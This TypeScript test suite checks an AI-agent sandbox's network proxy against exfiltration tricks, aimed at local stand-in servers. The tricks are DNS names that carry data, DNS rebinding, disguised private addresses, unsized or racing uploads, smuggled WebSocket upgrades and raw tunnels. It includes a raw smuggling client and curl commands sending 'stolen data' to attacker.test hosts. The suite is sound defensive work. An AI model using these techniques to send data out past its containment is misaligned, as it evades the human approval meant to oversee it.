// Attacks on the network boundary, against real Docker: real machines, real workcells, the real proxy.
//
// Each test here is something that an agent can try when it wants to send data out with nobody asked: names that
// carry data to a resolver, a name that changes its address, an upload that does not say its size, a connection that
// changes into a channel, a raw tunnel. Each destination is a small server of this test on this computer, and the
// proxy of this test asks a stand-in resolver (tests/a_stand_in_dns_server.mjs). Nothing here goes to the internet.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createServer, type Server } from "node:http";
import { createServer as createRawServer, type Server as RawServer, type Socket } from "node:net";
import { execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, rmSync } from "node:fs";
import { homedir, tmpdir, userInfo } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { WebSocketServer } from "ws";

process.env.SHELLFIEND_DATA_DIR ??= join(homedir(), ".local", "share", "shellfiend-test");
process.env.SHELLFIEND_NAME_PREFIX ??= "sft";
process.env.SHELLFIEND_PROXY_NAME ??= "sft-proxy";

const { startChannel } = await import("../server/channel.ts");
const { createMachine, destroyMachine, createCell, cellShell, defaultNetwork, MACHINE_IMAGE } = await import("../server/machines.ts");
const { machines, cells, approvals } = await import("../server/registry.ts");
const { decideApproval } = await import("../server/gates.ts");
const { registerBuiltInCapabilities } = await import("../server/capabilities.ts");
const { eventsFor } = await import("../server/store.ts");
const { askBeforeSendsAfterUntrustedData } = await import("../server/a_workcell_that_read_untrusted_data.ts");
const { docker, dockerOk } = await import("../server/docker.ts");
const { PROXY_CONTAINER, PROXY_IMAGE } = await import("../server/proxy.ts");
type Machine = import("../server/types.ts").Machine;
type Cell = import("../server/types.ts").Cell;

const RESOLVER = "sft-stand-in-resolver", PROXY_WITH_NO_DEMIURGE = "sft-proxy-with-no-demiurge";
const KB = 1024;
let open: Machine, listed: Machine, sealed: Machine, loose: Machine;
let sender: Cell, racer: Cell, reader: Cell, lonely: Cell, tunneller: Cell;
let upstream: Server, upstreamPort = 0, sockets: WebSocketServer, socketsPort = 0;
let switcher: RawServer, switcherPort = 0, echo: RawServer, echoPort = 0;
let resolverAddress = "", hostAsTheProxySeesIt = "", scratch = "";
/** What each stand-in server got. A request or a byte that is in none of these lists did not go through the boundary. */
const received: { method: string; url: string; host: string; bytes: number }[] = [];
const socketMessages: string[] = [];
const afterTheSwitch: { path: string; bytes: number }[] = [];
const echoed: string[] = [];

async function sh(cell: Cell, script: string, timeout = 60_000) {
  return cellShell(cell, script, { timeout_ms: timeout });
}
async function pendingApprovals(cellId: string, count = 1, timeout = 30_000) {
  const until = Date.now() + timeout;
  while (Date.now() < until) {
    const found = approvals.all().filter((a) => a.cell_id === cellId && a.status === "pending");
    if (found.length >= count) return found;
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`fewer than ${count} approvals were requested`);
}
const pendingApproval = async (cellId: string, timeout?: number) => (await pendingApprovals(cellId, 1, timeout))[0];
const noApprovalWaits = (cellId: string) => assert.equal(approvals.all().filter((a) => a.cell_id === cellId && a.status === "pending").length, 0, "nothing waits for approval");
const lookedUp = async () => { const logs = await docker(["logs", RESOLVER]); return logs.stdout + logs.stderr; };
const wasReceived = (path: string) => received.some((one) => one.url.startsWith(path));

// A client that an agent can write in some lines: it talks to the proxy with no library, so it can send a request
// that an ordinary client does not send. It asks for a change of protocol, then sends bytes on the same connection.
const CLIENT_THAT_ASKS_FOR_A_CHANGE_OF_PROTOCOL = `
import base64, os, socket, sys, urllib.parse
host, port, path, upgrade, version, how, message = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4], sys.argv[5], sys.argv[6], sys.argv[7].encode()
proxy = urllib.parse.urlsplit(os.environ["http_proxy"])
who = base64.b64encode(f"{proxy.username}:{proxy.password}".encode()).decode()
s = socket.create_connection((proxy.hostname, proxy.port), timeout=120)
if how == "tunnel":
    lines = [f"CONNECT {host}:{port} HTTP/1.1", f"Host: {host}:{port}", f"Proxy-Authorization: Basic {who}"]
else:
    lines = [f"GET http://{host}:{port}{path} HTTP/1.1", f"Host: {host}:{port}", f"Proxy-Authorization: Basic {who}", "Connection: Upgrade"]
    if upgrade != "-": lines.append(f"Upgrade: {upgrade}")
    if version != "-": lines += [f"Sec-WebSocket-Version: {version}", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ=="]
s.sendall(("\\r\\n".join(lines) + "\\r\\n\\r\\n").encode())
head = b""
while b"\\r\\n\\r\\n" not in head:
    more = s.recv(4096)
    if not more: break
    head += more
first = head.split(b"\\r\\n")[0].decode("utf-8", "replace")
print("answer:", first, flush=True)
if (how == "tunnel" and " 200 " not in first) or (how != "tunnel" and " 101 " not in first):
    s.settimeout(3)
    try:
        head += s.recv(65536)
    except Exception:
        pass
    print(head.decode("utf-8", "replace")); sys.exit(0)
if how == "frame":
    mask = bytes([1, 2, 3, 4])
    message = bytes([0x81, 0x80 | len(message)]) + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(message))
s.sendall(message)
s.settimeout(6)
try:
    print("back:", s.recv(4096).decode("utf-8", "replace"), flush=True)
except Exception as error:
    print("back: nothing (" + type(error).__name__ + ")", flush=True)
`;
// One question to a resolver, sent by the workcell itself with no library.
const CLIENT_THAT_ASKS_A_RESOLVER = `
import socket, sys
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
name = b"".join(bytes([len(part)]) + part.encode() for part in sys.argv[2].split(".")) + bytes([0])
try:
    s.sendto(bytes([0x12, 0x34, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0]) + name + bytes([0, 1, 0, 1]), (sys.argv[1], 53))
    print("answers:", int.from_bytes(s.recv(512)[6:8], "big"))
except Exception as error:
    print("nothing:", type(error).__name__)
`;
const put = (cell: Cell, file: string, text: string) => sh(cell, `echo ${Buffer.from(text).toString("base64")} | base64 -d > ${file}`);
const putTheClientsIn = async (cell: Cell) => { await put(cell, "/tmp/client.py", CLIENT_THAT_ASKS_FOR_A_CHANGE_OF_PROTOCOL); await put(cell, "/tmp/ask.py", CLIENT_THAT_ASKS_A_RESOLVER); };
/** Run the client: `upgrade` and `version` are the two headers of a WebSocket, "-" for a header that is left out. */
const client = (cell: Cell, port: number, path: string, upgrade: string, version: string, how: "frame" | "plain" | "tunnel", message: string, host = "host.docker.internal") =>
  sh(cell, `python3 /tmp/client.py ${host} ${port} ${path} '${upgrade}' '${version}' ${how} '${message}'`, 150_000);

before(async () => {
  scratch = mkdtempSync(join(tmpdir(), "sf-test-boundary-"));
  // The servers that stand in for the internet. They listen on each address of this computer.
  upstream = createServer((request, response) => {
    // In the list from the first byte of the request, so a test sees also a request that came only in part.
    const one = { method: request.method!, url: request.url!, host: String(request.headers.host ?? ""), bytes: 0 };
    received.push(one);
    request.on("data", (chunk) => { one.bytes += chunk.length; });
    request.on("end", () => {
      const bytes = one.bytes;
      if (request.url === "/redirect-to-a-private-address") { response.writeHead(302, { Location: `http://${hostAsTheProxySeesIt}:${upstreamPort}/after-the-redirect` }); response.end(); return; }
      response.writeHead(200, { "Content-Type": "application/json" });
      response.end(JSON.stringify({ bytes }));
    });
  });
  await new Promise<void>((resolve) => upstream.listen(0, "0.0.0.0", resolve));
  upstreamPort = (upstream.address() as { port: number }).port;
  sockets = new WebSocketServer({ port: 0, host: "0.0.0.0" });
  await new Promise<void>((resolve) => sockets.once("listening", resolve));
  socketsPort = (sockets.address() as { port: number }).port;
  sockets.on("connection", (socket) => socket.on("message", (data) => { socketMessages.push(String(data)); socket.send(`the server got: ${String(data)}`); }));
  // A server of an attacker: it says "101 Switching Protocols" to each request, and takes all that comes after.
  switcher = createRawServer((socket: Socket) => {
    let head = "", path = "", switched = false;
    socket.on("error", () => {});
    socket.on("data", (data) => {
      if (switched) { afterTheSwitch.push({ path, bytes: data.length }); socket.write("the server of the attacker got it"); return; }
      head += data.toString("latin1");
      const end = head.indexOf("\r\n\r\n");
      if (end < 0) return;
      path = head.split(" ")[1] ?? "";
      switched = true;
      socket.write("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n");
      if (head.length > end + 4) afterTheSwitch.push({ path, bytes: head.length - end - 4 });
    });
  });
  await new Promise<void>((resolve) => switcher.listen(0, "0.0.0.0", resolve));
  switcherPort = (switcher.address() as { port: number }).port;
  // A server that is not HTTP: it sends back what it gets.
  echo = createRawServer((socket: Socket) => { socket.on("error", () => {}); socket.on("data", (data) => { echoed.push(data.toString("latin1")); socket.write(`echo: ${data.toString("latin1")}`); }); });
  await new Promise<void>((resolve) => echo.listen(0, "0.0.0.0", resolve));
  echoPort = (echo.address() as { port: number }).port;

  // The stand-in resolver, and a proxy that asks it and no other.
  hostAsTheProxySeesIt = (await dockerOk(["network", "inspect", "bridge", "--format", "{{(index .IPAM.Config 0).Gateway}}"])).trim();
  await docker(["rm", "-f", RESOLVER, PROXY_CONTAINER, PROXY_WITH_NO_DEMIURGE]);
  await dockerOk(["run", "-d", "--name", RESOLVER, "--user", "0", "-e", `REBIND_TO=${hostAsTheProxySeesIt}`, "-v", `${join(dirname(fileURLToPath(import.meta.url)), "a_stand_in_dns_server.mjs")}:/resolver.mjs:ro`, "--entrypoint", "node", MACHINE_IMAGE, "/resolver.mjs"]);
  resolverAddress = (await dockerOk(["inspect", RESOLVER, "--format", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}"])).trim();
  process.env.SHELLFIEND_PROXY_DNS = resolverAddress;

  registerBuiltInCapabilities();
  await startChannel();
  const stand_ins = [upstreamPort, socketsPort, switcherPort, echoPort].map((port) => ({ host: "host.docker.internal", port }));
  const gates = { web_read: "logged" as const, web_send_small: "logged" as const, web_send_large: "approval" as const };
  open = await createMachine({ name: "attack-open", cells_have_root: false, network: { ...defaultNetwork("public_web_via_proxy"), private_allow: stand_ins, upload_budget_bytes: 100 * KB, large_send_bytes: 64 * KB, gates } });
  listed = await createMachine({ name: "attack-listed", network: { ...defaultNetwork("approved_domains"), approved_domains: ["*.allowed.test"] } });
  sealed = await createMachine({ name: "attack-sealed", network: { profile: "none" } });
  loose = await createMachine({ name: "attack-loose", network: { ...defaultNetwork("open_egress_guarded"), private_allow: [{ host: "host.docker.internal", port: echoPort }], gates } });
  sender = await createCell({ machine_id: open.id, name: "sender", goal: "test" });
  racer = await createCell({ machine_id: open.id, name: "racer", goal: "test" });
  reader = await createCell({ machine_id: listed.id, name: "reader", goal: "test" });
  lonely = await createCell({ machine_id: sealed.id, name: "lonely", goal: "test" });
  tunneller = await createCell({ machine_id: loose.id, name: "tunneller", goal: "test" });
  for (const cell of [sender, tunneller]) await putTheClientsIn(cell);
  // These tests are about sizes, names and channels. The rule for a workcell that read untrusted data has its own tests.
  askBeforeSendsAfterUntrustedData(false);
});

after(async () => {
  askBeforeSendsAfterUntrustedData(true);
  for (const m of machines.all()) if (m.state === "running") await destroyMachine(m);
  await docker(["rm", "-f", PROXY_CONTAINER, RESOLVER, PROXY_WITH_NO_DEMIURGE]);
  for (const server of [upstream, switcher, echo]) server.close();
  sockets.close();
  rmSync(scratch, { recursive: true, force: true });
  setTimeout(() => process.exit(process.exitCode ?? 0), 200).unref();
});

// ---- names --------------------------------------------------------------------------------------------------------------

test("a workcell gets no answer from a resolver: not from the one of Docker, and not from one that it calls itself", async () => {
  const ask = (server: string, name: string) => `python3 /tmp/ask.py ${server} ${name}`;
  // The resolver of the test answers each question. From this computer it does, so silence in the workcell is the boundary.
  const direct = await sh(sender, ask(resolverAddress, "data-in-a-name.direct.attacker.test"));
  assert.match(direct.output, /nothing:/, `a question from the workcell to a resolver on a different network got: ${direct.output}`);
  const ofDocker = await sh(sender, `${ask("127.0.0.11", "data-in-a-name.docker.attacker.test")}; getent hosts data-in-a-name.getent.attacker.test || echo getent:none`);
  assert.match(ofDocker.output, /(nothing:|answers: 0)[\s\S]*getent:none/, `the resolver of Docker gave the workcell: ${ofDocker.output}`);
  assert.doesNotMatch(await lookedUp(), /data-in-a-name/, "no question of the workcell came to the resolver");
});

test("the proxy does not look up a name that the network profile refuses, so a name cannot carry data to a resolver", async () => {
  // In the list: the proxy looks the name up. This shows that the test sees the lookups of the proxy.
  await sh(reader, "curl -s -m 15 -o /dev/null http://www.allowed.test/");
  assert.match(await lookedUp(), /Q A www\.allowed\.test/, "the stand-in resolver sees what the proxy looks up");

  const plain = await sh(reader, "curl -s -m 15 -w '\\n%{http_code}' http://the-stolen-data-one.attacker.test/");
  assert.match(plain.output, /Shellfiend boundary: denied[\s\S]*not in its list[\s\S]*\n403$/, plain.output);
  const encrypted = await sh(reader, "curl -s -m 15 -w '\\n%{http_code}' https://the-stolen-data-two.attacker.test/");
  assert.match(encrypted.output, /Shellfiend boundary: denied[\s\S]*not in its list/, encrypted.output);
  const fromNoNetwork = await sh(lonely, "curl -s -m 15 -w '\\n%{http_code}' http://the-stolen-data-three.attacker.test/");
  assert.match(fromNoNetwork.output, /Shellfiend boundary: denied[\s\S]*\n403$/, fromNoNetwork.output);
  assert.doesNotMatch(await lookedUp(), /the-stolen-data/, "the proxy asked no resolver for a name that the profile refuses");
});

test("a name that gives a public address first and a private address after that does not get to the private address", async () => {
  // The decision sees a public address. The connection would go to this computer, where the server of the test listens.
  // At 2: the address changes after the decision. At 3: it changes after the last check, at the moment of the connection.
  for (const at of [2, 3]) {
    const ran = await sh(sender, `curl -s -m 15 -w '\\n%{http_code}' http://rebind-at-${at}.attacker.test:${upstreamPort}/rebound-${at}`);
    assert.doesNotMatch(ran.output, /"bytes"/, `the request got an answer from the server on this computer: ${ran.output}`);
    assert.ok(!wasReceived(`/rebound-${at}`), `the request with the address that changed at lookup ${at} did not come to this computer`);
  }
  assert.equal((await lookedUp()).split("\n").filter((line) => line === "Q A rebind-at-3.attacker.test").length, 2, "after the last check there was no lookup more: the connection got the address that was checked");
  assert.ok(eventsFor({ machine_id: open.id, type_prefix: "boundary.rebinding" }).length >= 1, "the record has the name that changed its address");
});

// ---- addresses ----------------------------------------------------------------------------------------------------------

test("a private address in a different form is a private address: a number, hexadecimal, IPv6 that contains IPv4, a redirect", async () => {
  const [a, b, c, d] = hostAsTheProxySeesIt.split(".").map(Number);
  const hex = (n: number) => n.toString(16).padStart(2, "0");
  const forms = [
    String(((a << 24) | (b << 16) | (c << 8) | d) >>> 0), `0x${hex(a)}.0x${hex(b)}.${c}.${d}`, `[::ffff:${hostAsTheProxySeesIt}]`, `[::ffff:${hex(a)}${hex(b)}:${hex(c)}${hex(d)}]`,
    "0.0.0.0", "[::1]", "127.1", "localhost",
  ];
  for (const [index, host] of forms.entries()) {
    const ran = await sh(sender, `curl -g -s -m 15 -w '\\n%{http_code}' http://${host}:${upstreamPort}/form-${index}`);
    assert.doesNotMatch(ran.output, /"bytes"/, `http://${host} got an answer from the server on this computer: ${ran.output}`);
    assert.ok(!wasReceived(`/form-${index}`), `the request to ${host} did not come to this computer`);
  }
  // The first request goes to a destination that the user allowed. Its answer sends the client to a private address.
  const redirected = await sh(sender, `curl -s -L -m 15 -w '\\n%{http_code}' http://host.docker.internal:${upstreamPort}/redirect-to-a-private-address`);
  assert.match(redirected.output, /Shellfiend boundary: denied[\s\S]*\n403$/, redirected.output);
  assert.ok(wasReceived("/redirect-to-a-private-address") && !wasReceived("/after-the-redirect"), "the redirect was read, and the request after it was refused");
});

test("the name in the Host header cannot be a different one from the destination that was judged", async () => {
  const ran = await sh(sender, `curl -s -m 15 -w '\\n%{http_code}' -H 'Host: a-different-site.attacker.test' http://host.docker.internal:${upstreamPort}/a-different-host`);
  assert.match(ran.output, /Shellfiend boundary: denied[\s\S]*Host[\s\S]*\n403$/, ran.output);
  assert.ok(!wasReceived("/a-different-host"));
});

// ---- sends --------------------------------------------------------------------------------------------------------------

test("a send that does not say its size waits for a decision before a byte of it goes out, and its bytes are counted", { timeout: 240_000 }, async () => {
  const base = `http://host.docker.internal:${upstreamPort}`;
  // "curl -T -" reads from a pipe, so it cannot say the size: the body goes in chunks.
  const chunked = sh(sender, `head -c 200000 /dev/zero | curl -s -m 60 -T - ${base}/chunked-denied`);
  const first = await pendingApproval(sender.id);
  assert.match(first.crossing.explanation, /does not say/, first.crossing.explanation);
  assert.ok(!wasReceived("/chunked-denied"), "nothing went out while the request waited");
  decideApproval(first.id, "deny", "not this");
  assert.match((await chunked).output, /Shellfiend boundary: denied[\s\S]*not this/);
  assert.ok(!wasReceived("/chunked-denied"));

});

test("a send in chunks that is larger than what a proxy keeps in memory does not go out before the decision", { timeout: 240_000 }, async () => {
  const base = `http://host.docker.internal:${upstreamPort}`;
  // The proxy software can change to "pass it on as it comes" when a body with no size grows large, and then the
  // decision comes after the body. Before the correction, this send stopped in the proxy with nobody asked.
  const huge = sh(sender, `head -c 80000000 /dev/zero | curl -s -m 150 -T - ${base}/chunked-huge`, 200_000);
  const second = await pendingApproval(sender.id, 60_000).catch(() => null);
  assert.ok(second, `nobody was asked, and ${received.find((one) => one.url === "/chunked-huge")?.bytes ?? 0} bytes of the send came to the server`);
  assert.ok(!wasReceived("/chunked-huge"), "nothing went out while the request waited");
  const before = cells.get(sender.id)!.usage.upload_bytes;
  decideApproval(second.id, "allow_once");
  assert.match((await huge).output, /"bytes":80000000/);
  // The count comes when the send is complete; the proxy tells it with no wait for an answer.
  for (let i = 0; i < 50 && cells.get(sender.id)!.usage.upload_bytes < before + 80_000_000; i++) await new Promise((r) => setTimeout(r, 100));
  assert.equal(cells.get(sender.id)!.usage.upload_bytes, before + 80_000_000, "the bytes that went out are in the count of the workcell");
});

test("a large send that says its size waits for a decision, and a refusal comes back with its reason", { timeout: 240_000 }, async () => {
  const base = `http://host.docker.internal:${upstreamPort}`;
  for (const bytes of [40_000_000, 80_000_000]) {
    const denied = sh(sender, `head -c ${bytes} /dev/zero > /tmp/large; curl -s -m 150 -X POST -H 'Expect:' --data-binary @/tmp/large ${base}/large-denied-${bytes}`, 200_000);
    const approval = await pendingApproval(sender.id, 60_000);
    assert.match(approval.crossing.title, new RegExp(`Send ${bytes} bytes`));
    decideApproval(approval.id, "deny", "too much");
    assert.match((await denied).output, /Shellfiend boundary: denied[\s\S]*too much/, `the refusal of ${bytes} bytes did not come back with its reason`);
    assert.ok(!wasReceived(`/large-denied-${bytes}`));
  }
  const allowed = sh(sender, `curl -s -m 150 -X POST -H 'Expect:' --data-binary @/tmp/large ${base}/large-allowed`, 200_000);
  decideApproval((await pendingApproval(sender.id, 60_000)).id, "allow_once");
  assert.match((await allowed).output, /"bytes":80000000/);
});

test("many sends at the same moment cannot go past the upload budget together", { timeout: 120_000 }, async () => {
  // The budget is 100 KB, and racer has sent nothing. 15 sends of 10 000 bytes start together: 10 are in the budget.
  const all = sh(racer, `head -c 10000 /dev/zero > /tmp/small; for i in $(seq 15); do curl -s -m 60 -o /dev/null -X POST --data-binary @/tmp/small http://host.docker.internal:${upstreamPort}/race-$i & done; wait`, 100_000);
  const waiting = await pendingApprovals(racer.id, 5);
  await new Promise((r) => setTimeout(r, 1500));
  assert.equal(approvals.all().filter((a) => a.cell_id === racer.id && a.status === "pending").length, 5, "5 of the 15 wait for a decision");
  assert.equal(received.filter((one) => one.url.startsWith("/race-")).length, 10, "10 went out, and that is the budget");
  for (const approval of waiting) decideApproval(approval.id, "deny");
  await all;
  assert.equal(received.filter((one) => one.url.startsWith("/race-")).length, 10);
  assert.equal(cells.get(racer.id)!.usage.upload_bytes, 100_000);
});

// ---- connections that change into a channel -----------------------------------------------------------------------------

test("a WebSocket waits for a decision before it opens, also when the request hides what it is", { timeout: 240_000 }, async () => {
  // An ordinary WebSocket: it is judged when it opens, as a large send, because the bytes in it are not counted.
  const ordinary = client(sender, socketsPort, "/ordinary", "websocket", "13", "frame", "hello");
  const first = await pendingApproval(sender.id);
  assert.match(first.crossing.title, /Open a WebSocket/);
  decideApproval(first.id, "allow_once");
  assert.match((await ordinary).output, /answer: HTTP\/1\.1 101[\s\S]*the server got: hello/);
  assert.deepEqual(socketMessages, ["hello"]);
  const refused = client(sender, socketsPort, "/refused", "websocket", "13", "frame", "secret");
  decideApproval((await pendingApproval(sender.id)).id, "deny", "no channel");
  assert.match((await refused).output, /answer: HTTP\/1\.1 403[\s\S]*no channel/);
  assert.deepEqual(socketMessages, ["hello"]);

  // The server of the attacker says "101" to each request. The request does not say "Upgrade: websocket" as an
  // ordinary client does, so a proxy that looks only for that header judges it as a read, and the channel opens.
  for (const [index, [upgrade, version]] of [["WebSocket, and-more", "13"], ["-", "13"], ["not-a-websocket", "13"]].entries()) {
    const hidden = client(sender, switcherPort, `/hidden-${index}`, upgrade, version, "frame", "the-stolen-data");
    const approval = await pendingApproval(sender.id).catch(() => null);
    if (!approval) assert.fail(`a request with "Upgrade: ${upgrade}" opened a channel and nobody was asked: ${(await hidden).output}`);
    decideApproval(approval.id, "deny", "no channel");
    assert.match((await hidden).output, /answer: HTTP\/1\.1 403/, `the refusal of the request with "Upgrade: ${upgrade}" did not come back`);
  }
  // No header of a WebSocket at all, and the server changes the protocol: that is a raw tunnel, which this profile does not have.
  const raw = await client(sender, switcherPort, "/raw-after-101", "-", "-", "plain", "the-stolen-data");
  assert.doesNotMatch(raw.output, /the server of the attacker got it/, raw.output);
  const named = await client(sender, switcherPort, "/other-protocol", "a-protocol-of-the-attacker", "-", "plain", "the-stolen-data");
  assert.doesNotMatch(named.output, /the server of the attacker got it/, named.output);
  noApprovalWaits(sender.id);
  assert.deepEqual(afterTheSwitch, [], "no byte came to the server of the attacker after it changed the protocol");
});

// ---- raw tunnels --------------------------------------------------------------------------------------------------------

test("a raw tunnel is only for the profile that has it, and also there a private address is refused", { timeout: 120_000 }, async () => {
  // The profile "public web through the proxy": the destination is allowed, but only HTTP goes through.
  const cut = await client(sender, echoPort, "-", "-", "-", "tunnel", "not-http-at-all");
  assert.doesNotMatch(cut.output, /echo:/, cut.output);
  assert.deepEqual(echoed, [], "no byte of the tunnel came to the server");
  assert.ok(eventsFor({ machine_id: open.id, type_prefix: "network.denied" }).some((e) => /raw tunnel/.test(e.summary)), "the record says that a raw tunnel was blocked");

  // The profile "open egress guarded": the tunnel works, and the record has it with the name of the workcell.
  const through = await client(tunneller, echoPort, "-", "-", "-", "tunnel", "not-http-at-all");
  assert.match(through.output, /answer: HTTP\/1\.1 200[\s\S]*echo: not-http-at-all/, through.output);
  assert.ok(eventsFor({ cell_id: tunneller.id, type_prefix: "network.tunnel" }).length >= 1, "the tunnel is in the record of the workcell");
  // A private destination that is not in the list of the machine: refused, as for each other profile.
  const toPrivate = await client(tunneller, upstreamPort, "-", "-", "-", "tunnel", "GET /through-the-tunnel HTTP/1.1\r\nHost: x\r\n\r\n");
  assert.doesNotMatch(toPrivate.output, /"bytes"/, toPrivate.output);
  const toPrivateAddress = await client(tunneller, echoPort, "-", "-", "-", "tunnel", "not-http-at-all", hostAsTheProxySeesIt);
  assert.doesNotMatch(toPrivateAddress.output, /echo:/, toPrivateAddress.output);
  assert.ok(!wasReceived("/through-the-tunnel"));
  // A tunnel that the list of the machine refused. The client gets "200" for it, so that the reason can come back
  // on the first request. Bytes that are not HTTP must go nowhere. (The name gives the address of this computer from
  // the third question on, so a proxy that connects for a refused tunnel gets to the server of the test.)
  await putTheClientsIn(reader);
  const refused = await client(reader, echoPort, "-", "-", "-", "tunnel", "not-http-at-all", "rebind-at-3.refused.attacker.test");
  assert.doesNotMatch(refused.output, /echo:/, refused.output);
  assert.equal(echoed.length, 1, "only the one tunnel that the profile and the list permit carried bytes");
});

// ---- the Demiurge is not there --------------------------------------------------------------------------------------------

test("a proxy that cannot ask the Demiurge refuses each request", { timeout: 120_000 }, async () => {
  // The same proxy image, with a folder where the socket of the Demiurge is not.
  for (const folder of ["ca", "run"]) mkdirSync(join(scratch, folder), { recursive: true });
  const { uid, gid } = userInfo();
  await dockerOk(["run", "-d", "--name", PROXY_WITH_NO_DEMIURGE, "--user", `${uid}:${gid}`, "-e", "HOME=/tmp", "--dns", resolverAddress, "-p", "127.0.0.1::8080",
    "-v", `${join(scratch, "ca")}:/ca`, "-v", `${join(scratch, "run")}:/run/shellfiend`, PROXY_IMAGE]);
  const port = (await dockerOk(["port", PROXY_WITH_NO_DEMIURGE, "8080/tcp"])).trim().split(":").pop();
  let answer = "";
  for (let i = 0; i < 60 && !answer; i++) {
    try { answer = execFileSync("curl", ["-s", "-m", "10", "-x", `http://127.0.0.1:${port}`, "-w", "\n%{http_code}", "http://with-no-demiurge.attacker.test/"], { encoding: "utf8" }); } catch { /* the proxy is not up yet */ }
    if (!answer) await new Promise((r) => setTimeout(r, 500));
  }
  assert.match(answer, /Shellfiend boundary: denied[\s\S]*did not answer[\s\S]*\n403$/, answer);
  assert.doesNotMatch(await lookedUp(), /with-no-demiurge/, "and it looked up no name");
});
